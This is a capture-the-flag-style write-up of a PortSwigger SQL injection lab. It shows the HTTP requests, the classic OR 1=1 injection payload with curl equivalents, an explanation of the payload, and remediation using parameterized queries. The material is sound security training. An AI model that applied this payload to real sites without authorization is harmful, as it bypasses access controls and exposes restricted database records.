
# SQL Injection – Hidden Data Retrieval

![Security](https://img.shields.io/badge/Domain-Web%20Security-blue)
![SQLi](https://img.shields.io/badge/Vulnerability-SQL%20Injection-red)
![PortSwigger](https://img.shields.io/badge/Platform-PortSwigger-orange)
![Red Team](https://img.shields.io/badge/Category-Red%20Team-green)

## 1. Lab Overview

| Field | Details |
|---|---|
| Lab | SQL Injection – Hidden Data Retrieval |
| Platform | PortSwigger Web Security Academy |
| Domain | Web Application Security |
| Category | Red Team |
| Vulnerability | SQL Injection (SQLi) |
| Testing Type | Boolean-based SQL Injection |
| Tools | Burp Suite Community Edition |
| OS | Kali Linux |

## 2. Objective

Identify SQL Injection in the product filtering parameter and retrieve products beyond the intended category.

## 3. Testing Methodology

### Step 1 – Original HTTP Request

Captured the category filtering request using Burp Suite.

```http
GET /filter?category=Gifts HTTP/2
Host: YOUR-LAB-ID.web-security-academy.net
```

### Step 2 – Error Testing

```http
GET /filter?category=Gifts' HTTP/2
```

**Observation:** HTTP 500 Internal Server Error.

### Step 3 – SQL Injection Testing

**Payload:**

```sql
Gifts' OR 1=1--
```

**Modified HTTP Request:**

```http
GET /filter?category=Gifts'+OR+1=1-- HTTP/2
Host: YOUR-LAB-ID.web-security-academy.net
```

### Step 4 – Payload Analysis

| Component | Purpose |
|---|---|
| `'` | Attempts to close SQL string |
| `OR` | Adds alternative condition |
| `1=1` | Always-true condition |
| `--` | SQL comment marker |

## 4. Commands

**Launch Burp Suite:**

```bash
burpsuite
```

**Original Request:**

```bash
curl -i "https://YOUR-LAB-ID.web-security-academy.net/filter?category=Gifts"
```

**Modified Request:**

```bash
curl -i "https://YOUR-LAB-ID.web-security-academy.net/filter?category=Gifts%27%20OR%201%3D1--"
```

*Note: These are equivalent cURL examples. The demonstrated testing was performed using Burp Repeater.*

## 5. Findings & Impact

- SQL query logic was influenced by user-controlled input.
- Products from multiple categories were returned.
- Intended application-level filtering was bypassed.
- Similar vulnerabilities may expose restricted database records.

## 6. Remediation

- Use parameterized queries and prepared statements.
- Validate user-controlled input.
- Apply least-privilege database permissions.
- Avoid exposing detailed database errors.

**Secure Python Example:**

```python
query = "SELECT * FROM products WHERE category = ? AND released = 1"
cursor.execute(query, (category,))
```

## 7. Evidence

Store screenshots in the `screenshots/` directory.

- Original HTTP request
- Error response
- Modified SQL injection request
- Server response showing multiple products
- PortSwigger lab completion confirmation

## 8. Conclusion

This practical demonstrated how SQL Injection can manipulate database query logic through an untrusted URL parameter. Parameterized queries are the primary defense against this vulnerability.

## 9. References

- [PortSwigger – SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PortSwigger – SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [OWASP – SQL Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)

**Environment:** Authorized PortSwigger Web Security Academy lab only.

**Lab Status:** Pending final completion confirmation.
